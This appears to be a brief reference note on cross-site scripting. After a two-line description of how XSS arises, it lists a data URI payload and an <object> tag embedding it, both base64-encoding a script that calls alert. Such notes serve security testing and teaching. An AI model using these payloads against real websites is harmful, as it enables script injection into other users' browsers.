# Description

XSS attacks occur when:
* Data enters a Web app through an untrusted source.
* The data is sent to a user without being validated.


```
data:[mediatype][;base64],data

# XSS via data
data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4=

<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgiSGVsbG8iKTs8L3NjcmlwdD4="></object>
```